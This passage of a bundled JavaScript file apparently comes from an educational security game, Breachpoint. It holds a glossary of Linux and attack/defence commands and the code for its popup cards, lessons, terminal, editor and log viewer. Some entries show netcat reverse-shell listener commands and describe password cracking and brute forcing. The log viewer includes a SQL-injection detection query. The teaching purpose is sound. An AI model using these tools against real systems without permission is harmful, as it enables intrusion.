    stat: c2("Shows the details of one file: size, owner, permissions and when it last changed. Investigators use those times to work out what happened when.", { see: ["permissions", "cmd:ls"] }),
    file: c2("Looks at the contents of a file to guess what it really is. The name can lie: a program can be called invoice.pdf.", { see: ["cmd:strings", "malware"] }),
    diff: c2("Compares two files and prints only the lines that differ. Handy for spotting what someone changed in a settings file.", { see: ["config-file"] }),
    find: c2("Searches folders for files by name, age, owner or permission. It can also run a program on every result with -exec, which is why letting someone run find as root gives them full control.", { see: ["suid", "privilege-escalation", "cmd:grep"] }),
    chmod: c2("Changes who may read, write or run a file. The digits stand for owner, group and everyone else, where read is 4, write is 2 and run is 1. So 600 means only the owner can read and write.", { see: ["permissions", "cmd:chown"] }),
    chown: c2("Changes which user owns a file.", { see: ["permissions", "cmd:chmod"] }),
    /* text */
    grep: c2("Keeps only the lines that contain the text you ask for. It turns a log with thousands of lines into the few that matter.", { see: ["log", "pipe", "regex"] }),
    egrep: c2('The same as grep -E, where symbols such as | (meaning "or") work without extra typing.', { same: "grep", u: "egrep PATTERN file", e: ['egrep "Failed|Accepted" /var/log/auth.log'] }),
    awk: c2("Pulls columns out of text. $1 is the first word on each line, $2 the second, and so on. In a web log the first column is the visitor address.", { see: ["cmd:cut", "log", "pipe"] }),
    sed: c2("Finds and replaces text. With -i it changes the file itself, which makes it a quick way to flip one setting.", { see: ["config-file", "regex", "cmd:nano"] }),
    sort: c2("Puts lines in order. Add -n to sort by number and -r to put the biggest first.", { see: ["cmd:uniq", "pipe"] }),
    uniq: c2("Merges identical lines that sit next to each other. With -c it also counts them. Sort first, because it only compares neighbours.", { see: ["cmd:sort", "pipe"] }),
    cut: c2("Cuts one column out of each line, split on a character you choose with -d.", { see: ["cmd:awk"] }),
    tr: c2("Swaps or removes single characters, for example turning lower case into upper case.", { see: ["cmd:sed"] }),
    wc: c2('Counts lines, words and characters. With -l it counts only lines, which is a quick way to ask "how many?".', { see: ["cmd:grep", "pipe"] }),
    head: c2("Shows the first lines of a file. Good for seeing what a file looks like without printing all of it.", { see: ["cmd:tail"] }),
    tail: c2("Shows the last lines of a file, where the newest log entries are. With -f it keeps watching and prints new lines as they arrive.", { see: ["cmd:head", "log"] }),
    strings: c2("Pulls the readable text out of a program file. Addresses, passwords and messages often sit inside in plain sight.", { see: ["cmd:file", "malware"] }),
    xxd: c2("Shows the raw bytes of a file as hexadecimal numbers, with any readable text beside them.", { see: ["cmd:strings", "cmd:file"] }),
    hexdump: c2("Another tool that shows raw bytes.", { same: "xxd", u: "hexdump file", e: ["hexdump file.bin"] }),
    tee: c2('Writes what it receives to a file and also shows it on screen. "sudo tee" is the usual way to write to a file that only root may change.', { see: ["pipe", "redirect-output", "cmd:sudo"] }),
    echo: c2("Prints whatever text you give it. Together with > it is a fast way to make a small file.", { see: ["redirect-output"] }),
    printf: c2("Prints text like echo, with more control over the layout. It does not add a new line unless you write \\n.", { u: "printf 'text\\n'", e: ["printf 'hello\\n'"], see: ["cmd:echo"] }),
    /* identity */
    whoami: c2("Prints which user you are. After an attack step it answers the big question: am I root yet?", { see: ["root", "cmd:id"] }),
    id: c2("Shows your user number, your main group and every group you belong to. User number 0 is always root.", { see: ["uid", "group", "root"] }),
    groups: c2('Lists the groups a user belongs to. Membership of the sudo group usually means "may become root".', { u: "groups [user]", e: ["groups"], see: ["group", "cmd:id"] }),
    sudo: c2("Runs one command as root, the all-powerful user. sudo -l lists what you are allowed to run that way. Rules that are too generous are a classic way for attackers to take over a machine.", { see: ["root", "sudoers", "privilege-escalation"] }),
    su: c2("Switches to another user. It asks for the password of that user, while sudo asks for your own.", { see: ["cmd:sudo", "root"] }),
    passwd: c2("Changes a password. As root you can change anyone's, which is one way to lock an intruder out of a stolen account.", { see: ["etc-passwd", "cmd:usermod"] }),
    usermod: c2("Changes an existing account. -L locks its password and -U unlocks it. A locked password does not stop someone who logs in with an SSH key.", { see: ["account", "ssh-key"] }),
    useradd: c2("Creates a user account. An account nobody asked for is a warning sign, because attackers add them to get back in later.", { u: "useradd name", e: ["sudo useradd nora"], see: ["persistence", "account", "cmd:userdel"] }),
    adduser: c2("A friendlier way to create an account.", { same: "useradd", u: "adduser name", e: ["sudo adduser nora"] }),
    userdel: c2("Deletes a user account. With -r it removes their home folder too, so save any evidence first.", { see: ["cmd:useradd", "forensics"] }),
    deluser: c2("Another name for deleting an account.", { same: "userdel", u: "deluser name", e: ["sudo deluser support"] }),
    who: c2("Lists who is logged in at this moment and where they are connecting from.", { see: ["cmd:last", "cmd:w"] }),
    w: c2("Like who, and also shows what each person is running.", { same: "who", u: "w", e: ["w"] }),
    last: c2("Shows recent logins, newest first. A login from an address you do not recognise deserves a closer look.", { see: ["cmd:who", "log"] }),
    /* system */
    ps: c2(`Lists the programs that are running, who started them and their numbers. "ps aux" shows everyone's.`, { see: ["process", "pid", "cmd:kill"] }),
    top: c2("Shows running programs, with the busiest first. On a real system the list keeps updating.", { u: "top", e: ["top"], see: ["cmd:ps", "process"] }),
    kill: c2("Stops a program by its process number. Find the number with ps or ss first.", { see: ["pid", "cmd:ps", "cmd:pkill"] }),
    pkill: c2("Stops programs by name instead of number. With -u it stops everything a user is running, which throws them off the machine.", { see: ["cmd:kill", "process"] }),
    killall: c2("Stops every program with a given name.", { same: "pkill", u: "killall name", e: ["sudo killall nc"] }),
    ss: c2('Shows network connections. "ss -tulpn" lists what is listening for visitors, and "ss -tnp" lists who is connected right now.', { see: ["port", "socket", "reverse-shell"] }),
    netstat: c2("The older tool for the same job as ss.", { same: "ss", u: "netstat -tulpn", e: ["netstat -tulpn"] }),
    systemctl: c2("Starts, stops and checks background services such as the web server. Most services read their settings only when they start, so restart them after a change.", { see: ["service", "config-file", "cmd:journalctl"] }),
    service: c2("An older, shorter way to control services.", { same: "systemctl", u: "service NAME restart", e: ["sudo service ssh restart"] }),
    journalctl: c2("Reads the system journal, where Linux services write down what they do. -u picks one service.", { see: ["log", "service"] }),
    crontab: c2("Shows the jobs a user has scheduled to run on their own. Attackers hide here so that their program keeps coming back.", { see: ["cron", "persistence"] }),
    df: c2("Shows how full each disk is.", { u: "df", e: ["df"], see: ["cmd:free"] }),
    free: c2("Shows how much memory is in use and how much is left.", { u: "free", e: ["free"], see: ["cmd:df"] }),
    uname: c2("Prints the operating system and kernel version. Attackers check it for known holes, and defenders check it for missing updates.", { u: "uname -a", e: ["uname -a"], see: ["kernel", "patch"] }),
    hostname: c2("Prints the name of the machine you are on. Useful when you have several terminals open.", { u: "hostname", e: ["hostname"], see: ["host"] }),
    date: c2("Prints the current date and time.", { u: "date", e: ["date"] }),
    uptime: c2("Shows how long the machine has been running since its last restart.", { u: "uptime", e: ["uptime"] }),
    env: c2("Lists environment variables, the named settings your shell hands to programs. Passwords are sometimes left in them.", { u: "env", e: ["env"], see: ["environment-variable"] }),
    export: c2("Sets an environment variable for the programs you start from this shell.", { u: "export NAME=value", e: ["export TARGET=10.10.10.20"], see: ["environment-variable"] }),
    /* shell words */
    type: c2("Tells you what a command name refers to: a program on disk or something built into the shell.", { u: "type name", e: ["type cd"], see: ["cmd:which"] }),
    which: c2("Shows where a program is stored on disk.", { u: "which name", e: ["which nmap"], see: ["cmd:type", "path-variable"] }),
    for: c2("Repeats a command for each item in a list. It saves typing the same thing for ten machines.", { u: "for x in LIST; do COMMAND; done", e: ["for i in 20 30 40; do ping -c 1 10.10.10.$i; done"], see: ["script", "cmd:while"] }),
    while: c2("Repeats commands for as long as a test is true.", { u: "while TEST; do COMMAND; done", see: ["cmd:for", "script"] }),
    if: c2("Runs commands only when a test succeeds.", { u: "if TEST; then COMMAND; fi", see: ["script"] }),
    function: c2("Gives a name to a group of commands so you can run them all with one word.", { u: "function name { COMMANDS; }", see: ["script"] }),
    true: c2("Does nothing and reports success. Used in scripts.", { u: "true", see: ["script"] }),
    false: c2("Does nothing and reports failure. As a login shell it is a way to stop an account from logging in.", { u: "false", see: ["script"] }),
    bash: c2("The most common Linux shell, the program that reads what you type. Starting bash as root gives you a root shell.", { u: "bash [script]", e: ["bash scan.sh"], see: ["shell", "root", "script"] }),
    sh: c2("The basic shell that every Unix-like system has.", { same: "bash", u: "sh [script]", e: ["sh scan.sh"] }),
    dash: c2("A small, fast shell used for system scripts on Debian and Ubuntu.", { same: "bash", u: "dash [script]", e: ["dash scan.sh"] }),
    /* network */
    ip: c2('Shows how this machine is connected. "ip a" lists its addresses and "ip r" shows which way traffic leaves.', { see: ["ip-address", "network-interface", "routing-table"] }),
    ifconfig: c2("The older tool for showing addresses.", { same: "ip", u: "ifconfig", e: ["ifconfig"] }),
    ping: c2('Asks a machine "are you there?" and times the answer. No answer does not prove it is off, because many firewalls ignore ping.', { see: ["icmp", "latency", "cmd:nmap"] }),
    dig: c2("Asks DNS which address belongs to a name. Add a record type such as MX to ask for something else.", { see: ["dns", "dns-record", "zone-transfer"] }),
    nslookup: c2("A simpler tool that asks DNS for an address.", { same: "dig", u: "nslookup name", e: ["nslookup shop.tayri.lab"] }),
    host: c2("The shortest way to look a name up in DNS.", { same: "dig", u: "host name", e: ["host shop.tayri.lab"] }),
    whois: c2("Looks up who registered a domain name. It asks a public register, so the target never sees it.", { see: ["domain", "reconnaissance"] }),
    curl: c2("Fetches a web page as raw text and lets you control every part of the request. -i also shows the headers, -d sends form data and -b sends a cookie.", { see: ["http", "http-header", "cookie"] }),
    wget: c2("Downloads a file from the web and saves it to disk.", { u: "wget URL", e: ["wget http://shop.tayri.lab/robots.txt"], see: ["cmd:curl", "http"] }),
    ssh: c2("Opens a secure terminal on another machine. Everything you type is encrypted on the way. It logs you in with a password or, better, a key.", { see: ["ssh-protocol", "ssh-key", "brute-force"] }),
    scp: c2("Copies files to or from another machine through SSH, so the contents are encrypted on the way.", { see: ["cmd:ssh", "exfiltration"] }),
    nc: c2("Netcat. Opens a plain connection to a port, or listens on one with -l. Useful for testing, and also how a simple reverse shell is caught.", { see: ["port", "reverse-shell", "banner"] }),
    ncat: c2("A newer version of netcat, made by the nmap project.", { same: "nc", u: "ncat HOST PORT", e: ["ncat -lvnp 4444"] }),
    netcat: c2("The full name of nc.", { same: "nc", u: "netcat HOST PORT", e: ["netcat -lvnp 4444"] }),
    tcpdump: c2("Records the packets passing through this machine. With -A it prints their contents, which shows why sending passwords without encryption is dangerous.", { see: ["packet", "sniffing", "encryption"] }),
    python3: c2("Runs Python programs. In this lab it is used for its one-line web server, a quick way to hand files to another machine.", { see: ["http", "script"] }),
    python: c2("Another name for Python.", { same: "python3", u: "python -m http.server PORT", e: ["python -m http.server 8000"] }),
    /* attack */
    nmap: c2("Finds out which machines are on a network, which ports they have open and which software answers there. Use -sn to look for machines only and -sV to identify versions. Scan only what you have permission to scan.", { see: ["port-scan", "port", "ping-sweep", "scope"] }),
    gobuster: c2("Guesses page and folder names on a website from a wordlist, to find pages nobody linked to. It is noisy: every wrong guess leaves a 404 in the log.", { see: ["wordlist", "http-status", "reconnaissance"] }),
    hydra: c2("Tries many passwords against a login, over the network. It is loud, because every wrong guess is written to the log of the target.", { see: ["brute-force", "wordlist", "cmd:john"] }),
    john: c2("John the Ripper. Works out passwords from stolen hashes by hashing each guess and comparing. It runs on your own machine, so the target sees nothing.", { see: ["hash", "cracking", "wordlist"] }),
    hashcat: c2("Cracks hashes very fast, usually with a graphics card. You choose the hash type by number: -m 0 is MD5 and -m 1400 is SHA-256.", { see: ["hash", "cracking", "cmd:john"] }),
    hashid: c2("Guesses which type of hash you have from its length and shape. Several types look alike, so treat the answer as a hint.", { see: ["hash", "cmd:hashcat"] }),
    submit: c2("Hands in a flag. This command belongs to Breachpoint and does not exist on real systems.", { see: ["flag"] }),
    newip: c2("Gives you a different lab address after a defender blocks you. It belongs to Breachpoint, and shows why blocking one address is rarely enough.", { see: ["ip-address", "firewall"] }),
    /* defense */
    ufw: c2("A simple firewall for Linux. Block everything incoming by default, then allow only the ports you need. Allow SSH before you enable it, or you can lock yourself out.", { see: ["firewall", "default-deny", "port"] }),
    "fail2ban-client": c2("Controls fail2ban, a service that reads the logs and blocks an address after too many failed logins.", { see: ["fail2ban", "brute-force", "firewall"] }),
    isolate: c2("Cuts a machine off from the network so an attacker or a virus cannot spread from it. The machine stays on, so you can still investigate. This command belongs to Breachpoint; real teams do the same from their security tools.", { see: ["containment", "incident-response"] }),
    /* crypto */
    base64: c2("Turns any data into plain letters and digits, and back again with -d. It is a way of writing data, not a way of protecting it: anyone can undo it.", { see: ["encoding", "encryption"] }),
    md5sum: c2("Calculates the MD5 fingerprint of a file. MD5 is broken, because two different files can be made to share one fingerprint. Use sha256sum when it matters.", { see: ["hash", "md5", "cmd:sha256sum"] }),
    sha1sum: c2("Calculates the SHA-1 fingerprint of a file. SHA-1 is also considered broken.", { u: "sha1sum file", e: ["sha1sum update.bin"], see: ["hash", "cmd:sha256sum"] }),
    sha256sum: c2("Calculates the SHA-256 fingerprint of a file. If it matches the one the maker published, the file was not changed on the way to you.", { see: ["hash", "integrity"] }),
    sha512sum: c2("The same idea as sha256sum with a longer fingerprint.", { same: "sha256sum", u: "sha512sum file", e: ["sha512sum update.bin"] }),
    openssl: c2("A toolkit for encryption. It can lock files with a password, make keys and inspect the certificates that websites use.", { see: ["encryption", "tls", "certificate"] }),
    /* help */
    man: c2("Opens the manual for a command: what it does, its options and examples. Here you can also just click the command name.", { see: ["cmd:help"] }),
    help: c2("Lists the commands on the machine you are on. Different machines have different tools.", { see: ["cmd:man"] }),
    history: c2("Lists the commands you typed earlier. Investigators read it to see what an intruder did.", { see: ["forensics"] }),
    clear: c2("Wipes the screen. Nothing is deleted; it only tidies the view."),
    exit: c2("Closes the current shell. If you are logged in to another machine or have become root, it takes you one step back.", { see: ["shell", "cmd:ssh"] }),
    logout: c2("Leaves a login session.", { same: "exit", u: "logout", e: ["logout"] }),
    neofetch: c2("Prints a summary of the system next to its logo. Purely for show."),
    fastfetch: c2("A faster take on neofetch.", { same: "neofetch", u: "fastfetch", e: ["fastfetch"] })
  };
  var COMMON_WORDS = new Set("find cut sort who last file type which for while if function help man history clear exit logout host hostname date top kill id head tail less more touch service free strings true false export env uptime isolate submit edit stat groups diff ip w ss su sh dash cat python bash ping echo".split(" "));
  var opts = (name) => MAN[name]?.o || [];
  var COMMAND_ENTRIES = Object.entries(CMD).map(([name, x]) => {
    const base = x.same && CMD[x.same];
    return {
      id: "cmd:" + name,
      title: name,
      cat: "Commands",
      command: true,
      names: [name],
      text: x.what,
      usage: MAN[name]?.u || x.u,
      examples: (MAN[name]?.e || x.e || []).slice(0, 3),
      options: opts(name),
      see: [...x.same ? ["cmd:" + x.same] : [], ...x.see || base?.see || []].filter((s2) => s2 !== "cmd:" + name)
    };
  });

  // src/glossary/match.js
  var ENTRIES = [...COMMAND_ENTRIES, ...TERMS].sort((a, b) => a.title.replace(/^\W+/, "").localeCompare(b.title.replace(/^\W+/, ""), "en", { sensitivity: "base" }));
  var byId = new Map(ENTRIES.map((e) => [e.id, e]));
  var exact = /* @__PURE__ */ new Map();
  var loose = /* @__PURE__ */ new Map();
  for (const e of ENTRIES) for (const n of e.names) (e.command || /[A-Z]/.test(n) ? exact : loose).set(n, e);
  var lookup = (s2) => exact.get(s2) || loose.get(s2.toLowerCase());
  var quote = (s2) => s2.replace(/[.*+?^${}()|[\]\\/]/g, "\\$&");
  var names = [...new Set(ENTRIES.flatMap((e) => e.names))].sort((a, b) => b.length - a.length);
  var FIND = new RegExp(`(?<![\\w./:@=$-])(?:${names.map(quote).join("|")})(?![\\w=@]|[:/.-]\\w|:\\/)`, "gi");
  var AT_START = /(?:^|[|;&(]|\bsudo|\b[Tt]ry:|\bthen:|-exec)\s*$/;
  var HAS_ARGS = /^\s+(?:-{1,2}\w|[/~'"|]|\.\.?(?:\s|$)|[\w./-]+\.(?:txt|log|md|conf|csv|sh|py|bak|bin|enc)\b)/;
  var usedAsCommand = (text, i, end, code) => code ? AT_START.test(text.slice(0, i)) : HAS_ARGS.test(text.slice(end));
  function findTerms(text, { code = false, seen = /* @__PURE__ */ new Set() } = {}) {
    const out = [];
    FIND.lastIndex = 0;
    for (let m2; m2 = FIND.exec(text); ) {
      const start = m2.index, end = start + m2[0].length;
      let e = lookup(m2[0]);
      if (e?.command && COMMON_WORDS.has(m2[0]) && !usedAsCommand(text, start, end, code)) e = loose.get(m2[0].toLowerCase());
      if (!e || seen.has(e.id)) continue;
      seen.add(e.id);
      out.push({ start, end, entry: e });
    }
    return out;
  }
  var define = (s2) => {
    const q = s2.trim();
    return lookup(q) || lookup(q.toLowerCase()) || lookup(q.toUpperCase()) || null;
  };
  function search(q, cat = "") {
    const s2 = q.trim().toLowerCase();
    const pool = cat ? ENTRIES.filter((e) => e.cat === cat) : ENTRIES;
    if (!s2) return pool;
    const score = (e) => {
      const n = [e.title, ...e.names].map((x) => x.toLowerCase());
      if (n.includes(s2)) return 0;
      if (n.some((x) => x.startsWith(s2))) return 1;
      if (n.some((x) => x.includes(s2))) return 2;
      return s2.length > 2 && `${e.text} ${e.why || ""}`.toLowerCase().includes(s2) ? 3 : 9;
    };
    return pool.map((e) => [score(e), e]).filter(([n]) => n < 9).sort((a, b) => a[0] - b[0]).map(([, e]) => e);
  }

  // src/ui/glossary.js
  function linkTerms(root) {
    const seen = new Set([...root.querySelectorAll("[data-gl]")].map((x) => x.dataset.gl));
    const walk = document.createTreeWalker(root, NodeFilter.SHOW_TEXT, { acceptNode: (n) => n.parentElement.closest("button,a,input,textarea,[data-gl]") ? NodeFilter.FILTER_REJECT : NodeFilter.FILTER_ACCEPT });
    const nodes = [];
    while (walk.nextNode()) nodes.push(walk.currentNode);
    for (const n of nodes) {
      const text = n.data, hits = findTerms(text, { code: !!n.parentElement.closest("code,strong"), seen });
      if (!hits.length) continue;
      const parts = [];
      let at = 0;
      for (const { start, end, entry } of hits) {
        parts.push(text.slice(at, start), h("span", { class: "gl", "data-gl": entry.id, role: "button", tabindex: "0", "aria-haspopup": "dialog" }, text.slice(start, end)));
        at = end;
      }
      n.replaceWith(...parts, text.slice(at));
    }
    return root;
  }
  function body(e, go, { full = false } = {}) {
    const see = e.see.map((id) => byId.get(id)).filter(Boolean);
    return [
      h("p", { class: "gl-text" }, e.text),
      e.why && h("p", { class: "gl-why" }, h("b", {}, "Why it matters "), e.why),
      e.usage && h("div", { class: "gl-sec" }, h("h5", {}, "How to type it"), h("code", {}, e.usage)),
      e.examples?.length ? h("div", { class: "gl-sec" }, h("h5", {}, full && e.examples.length > 1 ? "Examples" : "Example"), ...e.examples.slice(0, full ? 3 : 1).map((x) => h("code", {}, x))) : null,
      full && e.options?.length ? h("div", { class: "gl-sec" }, h("h5", {}, "Options"), h("pre", {}, e.options.join("\n"))) : null,
      see.length ? h("div", { class: "gl-see" }, h("h5", {}, "Related"), ...see.map((s2) => h("button", { onclick: () => go(s2.id) }, s2.title))) : null
    ].filter(Boolean);
  }
  var heading = (e) => h("div", { class: "gl-h" }, h("h4", { class: e.command ? "mono" : "" }, e.title), h("span", { class: "gl-cat" }, e.command ? "Command" : e.cat));
  var card = null;
  var onOpen = () => {
  };
  function closeCard() {
    if (!card) return;
    const { node, back } = card;
    card = null;
    node.remove();
    if (back?.isConnected) back.focus({ preventScroll: true });
  }
  function showCard(id, rect, back) {
    if (card) card.node.remove();
    const node = h("div", { class: "gl-card", role: "dialog", "aria-label": "Explanation" });
    const fill = (e) => {
      node.replaceChildren(
        h("div", { class: "gl-top" }, heading(e), h("button", { class: "gl-x", "aria-label": "Close", html: ICON.x, onclick: closeCard })),
        h("div", { class: "gl-body" }, ...body(e, (to) => fill(byId.get(to)))),
        h("div", { class: "gl-foot" }, h("button", { onclick: () => {
          card = null;
          node.remove();
          onOpen(e.id);
        } }, "Open in glossary"), h("kbd", {}, "Esc"))
      );
      place();
    };
    const place = () => {
      const w = node.offsetWidth, ht = node.offsetHeight, gap = 8, W = innerWidth, H = innerHeight;
      const below = rect.bottom + gap + ht <= H - gap, above = rect.top - gap - ht >= gap;
      node.style.left = Math.max(gap, Math.min(rect.left, W - w - gap)) + "px";
      node.style.top = (below ? rect.bottom + gap : above ? rect.top - gap - ht : Math.max(gap, H - ht - gap)) + "px";
    };
    document.body.append(node);
    card = { node, back };
    fill(byId.get(id));
  }
  function wordAt(line, x, y) {
    const walk = document.createTreeWalker(line, NodeFilter.SHOW_TEXT), r = document.createRange();
    while (walk.nextNode()) {
      const n = walk.currentNode;
      r.selectNodeContents(n);
      if (![...r.getClientRects()].some((b) => x >= b.left && x <= b.right && y >= b.top && y <= b.bottom)) continue;
      for (const m2 of n.data.matchAll(/[\w/][\w./-]*/g)) {
        r.setStart(n, m2.index);
        r.setEnd(n, m2.index + m2[0].length);
        const b = [...r.getClientRects()].find((q) => x >= q.left && x <= q.right && y >= q.top && y <= q.bottom);
        if (b) return { word: m2[0].replace(/[.:-]+$/, ""), rect: b };
      }
    }
    return null;
  }
  function initGlossary({ open }) {
    onOpen = open;
    let back = null;
    document.addEventListener("mousedown", (e) => {
      if (card && !card.node.contains(e.target)) {
        card.back = null;
        closeCard();
      }
      const g = e.target.closest?.(".gl");
      if (!g) return;
      back = document.activeElement;
      if (!g.closest("code")) {
        e.preventDefault();
        e.stopPropagation();
      }
    }, true);
    document.addEventListener("click", (e) => {
      const g = e.target.closest?.(".gl");
      if (g) {
        if (getSelection().toString()) return;
        showCard(g.dataset.gl, g.getClientRects()[0], back);
        if (back !== document.body) back?.focus?.({ preventScroll: true });
        return;
      }
      const line = e.ctrlKey && e.target.closest?.(".term-line");
      if (!line) return;
      const hit = wordAt(line, e.clientX, e.clientY), entry = hit && define(hit.word);
      if (entry) showCard(entry.id, hit.rect, document.activeElement);
    });
    document.addEventListener("keydown", (e) => {
      if (e.key === "F1") {
        e.preventDefault();
        closeCard();
        open();
        return;
      }
      if (card && e.key === "Escape") {
        e.preventDefault();
        e.stopPropagation();
        closeCard();
        return;
      }
      const g = (e.key === "Enter" || e.key === " ") && e.target.closest?.(".gl");
      if (g) {
        e.preventDefault();
        showCard(g.dataset.gl, g.getClientRects()[0], g);
        card.node.querySelector(".gl-x").focus();
      }
    }, true);
    document.addEventListener("scroll", (e) => {
      if (card && !card.node.contains(e.target) && !e.target.closest?.(".term")) closeCard();
    }, true);
    addEventListener("resize", closeCard);
  }
  function GlossaryApp(startId) {
    let cat = "", cur = null;
    const trail = [];
    const input = h("input", { placeholder: `Search ${ENTRIES.length} terms and commands`, spellcheck: "false", "aria-label": "Search the glossary" });
    const chips = h("div", { class: "gl-chips" }), list = h("div", { class: "gl-list" }), detail = h("div", { class: "gl-detail" });
    const node = h("div", { class: "glossary" }, h("div", { class: "gl-side" }, h("div", { class: "gl-q" }, input), chips, list), detail);
    const mark = () => list.querySelectorAll("button").forEach((b) => b.classList.toggle("sel", b.dataset.id === cur));
    const show = (id, { keep = true } = {}) => {
      const e = byId.get(id);
      if (!e) return;
      if (keep && cur && cur !== id) trail.push(cur);
      cur = id;
      node.classList.add("reading");
      mark();
      const backBtn = h("button", { class: "gl-back", onclick: () => {
        const p = trail.pop();
        if (p) show(p, { keep: false });
        else {
          node.classList.remove("reading");
          input.focus();
        }
      } }, h("span", { class: "ic", html: ICON.back }), trail.length ? byId.get(trail.at(-1)).title : "All terms");
      if (!trail.length) backBtn.classList.add("root");
      detail.replaceChildren(backBtn, heading(e), ...body(e, show, { full: true }));
      detail.scrollTop = 0;
    };
    const render = () => {
      const hits = search(input.value, cat);
      list.replaceChildren(...hits.map((e) => h("button", { "data-id": e.id, onclick: () => {
        trail.length = 0;
        show(e.id, { keep: false });
      } }, h("span", { class: e.command ? "nm mono" : "nm" }, e.title), h("span", { class: "gl-cat" }, e.command ? "Command" : e.cat))));
      if (!hits.length) list.append(h("div", { class: "gl-none" }, `Nothing matches "${input.value.trim()}"${cat ? ` in ${cat}` : ""}.`, cat && search(input.value).length ? h("button", { class: "gl-all", onclick: () => {
        cat = "";
        drawChips();
        render();
        input.focus();
      } }, "Search all categories") : null));
      list.scrollTop = 0;
      mark();
    };
    const chip = (label, v) => h("button", { class: v === cat ? "on" : "", "aria-pressed": String(v === cat), onclick: () => {
      cat = v;
      drawChips();
      render();
    } }, label);
    const drawChips = () => chips.replaceChildren(chip("All", ""), ...CATEGORIES.map((c3) => chip(c3, c3)));
    input.addEventListener("input", () => {
      node.classList.remove("reading");
      render();
    });
    input.addEventListener("keydown", (e) => {
      if (e.key === "Enter") list.querySelector("button")?.click();
      else if (e.key === "ArrowDown") {
        e.preventDefault();
        list.querySelector("button")?.focus();
      }
    });
    list.addEventListener("keydown", (e) => {
      const d = { ArrowDown: "nextElementSibling", ArrowUp: "previousElementSibling" }[e.key];
      if (!d) return;
      e.preventDefault();
      (document.activeElement[d] || (d[0] === "p" ? input : null))?.focus();
    });
    drawChips();
    render();
    detail.append(h("div", { class: "gl-none" }, "Pick a word to see what it means."));
    if (startId) show(startId, { keep: false });
    return { icon: ICON.glossary, title: "Glossary", sub: `${ENTRIES.length} entries`, node, glossary: true, show, focus: () => {
      if (!node.contains(document.activeElement)) input.focus();
    } };
  }

  // src/ui/apps.js
  function TermApp(session2, entry, wm2) {
    const t2 = new Terminal(session2, entry, { onEdit: (ctx) => wm2.open(EditorApp(session2, ctx, wm2)) });
    session2.terms.push(t2);
    return { icon: ICON.term, title: "Terminal", sub: `${entry.user}@${entry.host}`, node: t2.root, focus: () => t2.focus(), term: t2, dispose: () => {
      const i = session2.terms.indexOf(t2);
      if (i >= 0) session2.terms.splice(i, 1);
    } };
  }
  function EditorApp(session2, ctx, wm2) {
    const { host, path, user, fs } = ctx;
    const canWrite = fs.canCreate(user, path);
    const ta = h("textarea", { spellcheck: "false" }, fs.read(path) || "");
    if (!canWrite) ta.readOnly = true;
    const node = h(
      "div",
      { class: "editor" },
      h("div", { class: "eh" }, ICON_span(ICON.edit), h("span", {}, path), h("span", { class: "muted" }, canWrite ? `${host.name} \u2014 editing` : `${host.name} \u2014 read only`)),
      ta,
      h(
        "div",
        { class: "ef" },
        h("button", { class: "cancel", onclick: () => win.close() }, "Close"),
        canWrite && h("button", { class: "save", onclick: () => {
          fs.put(path, ta.value, fs.get(path) ? {} : { owner: user.name });
          session2.w.emit("fs", { host: host.name, path });
          wm2.toast("Saved " + path, "good");
          win.close();
        } }, "Save (write)")
      )
    );
    const app = { icon: ICON.edit, title: "Editor", sub: path.split("/").pop(), node, focus: () => ta.focus() };
    const win = { close: () => wm2.closeApp(app) };
    app._win = win;
    app.bindWin = (w) => win.close = () => wm2.close(w);
    return app;
  }
  var ICON_span = (i) => h("span", { class: "ic", html: i });
  function LessonApp(session2, wm2) {
    const m2 = session2.mission;
    const stepsEl = h("ul", { class: "steps" });
    const progFill = h("i");
    const badge = h("div", { class: "win-badge" }, ICON_span(ICON.check), "Mission complete!");
    const steps = m2.steps.map((st, i) => {
      const box = h("div", { class: "box" }, String(i + 1));
      const hint = h("div", { class: "hint", html: md(st.hint || "") });
      const hb = h("button", { class: "hintbtn", onclick: () => hint.classList.toggle("show") }, "Show hint");
      const row = h("li", { class: "step", "data-i": i }, box, h("div", { class: "txt" }, h("div", { class: "do", html: md(st.do) }), hb, hint));
      stepsEl.append(row);
      return { row, box, st };
    });
    const node = h(
      "div",
      { class: "lesson" },
      h("div", { class: "lesson-h" }, h("div", { class: "track" }, `${m2.track} \xB7 Level ${m2.level}`), h("h2", {}, m2.title)),
      h("div", { class: "lesson-body" }, h("div", { html: md(m2.brief) }), stepsEl),
      h("div", { class: "lesson-foot" }, h("div", { class: "bar-prog" }, progFill), badge)
    );
    node.querySelectorAll(".lesson-body > div, .step .do, .step .hint").forEach((b) => linkTerms(b));
    let doneCount = -1;
    const refresh = () => {
      let done = 0, firstOpen = -1;
      steps.forEach((s2, i) => {
        const ok = session2.stepDone(i);
        s2.row.classList.toggle("done", ok);
        if (ok) {
          done++;
          s2.box.innerHTML = ICON.check;
        } else {
          s2.box.textContent = String(i + 1);
          if (firstOpen < 0) firstOpen = i;
        }
        s2.row.classList.toggle("active", i === firstOpen);
      });
      progFill.style.width = `${done / steps.length * 100}%`;
      if (done > doneCount && done > 0) {
        doneCount = done;
        if (done < steps.length) wm2.toast(`Step ${done} done \u2713`, "good");
      }
      if (done === steps.length) {
        badge.classList.add("show");
        if (!session2._won) {
          session2.win();
        }
      }
    };
    const off = session2.w.on(() => refresh());
    session2.onCheck = refresh;
    refresh();
    return { icon: m2.track === "Defense" ? ICON.shield : m2.track === "Attack" ? ICON.target : ICON.book, title: "Lesson", sub: m2.title, node, focus: refresh, dispose: () => off() };
  }
  function LogApp(session2, wm2) {
    const w = session2.w;
    const input = h("input", { placeholder: "e.g.  type:ssh_fail | count by ip > 5 in 60s", spellcheck: "false" });
    const result = h("div", { class: "result" });
    const summary = h("div", { class: "summary", style: { display: "none" } });
    const chips = ["type:ssh_fail | count by ip > 5 in 60s", 'source:auth "Failed password"', "type:ssh_ok", "type:privesc", "type:useradd", "source:web status:404", '"union select"'];
    let last = "";
    const render = (q) => {
      last = q;
      result.innerHTML = "";
      let r;
      try {
        r = runQuery(q || "", w.events);
      } catch (e) {
        summary.style.display = "block";
        summary.textContent = e.message;
        return;
      }
      const hits = r.hits.slice(-400);
      summary.style.display = "block";
      if (r.groups) {
        summary.innerHTML = `${r.hits.length} events match. ${r.alerts.length ? `<span class="an-yellow">\u26A0 ${r.alerts.length} group(s) cross the threshold.</span>` : "No group crosses the threshold."}`;
        r.groups.slice(0, 30).forEach(([k, n]) => {
          const hot = r.alerts.some((a) => a.key === k);
          result.append(h("div", { class: "grp" }, h("span", { class: hot ? "an-yellow" : "" }, k || "(all)"), h("b", {}, String(n))));
        });
        session2.onLogQuery?.(q, r);
      } else {
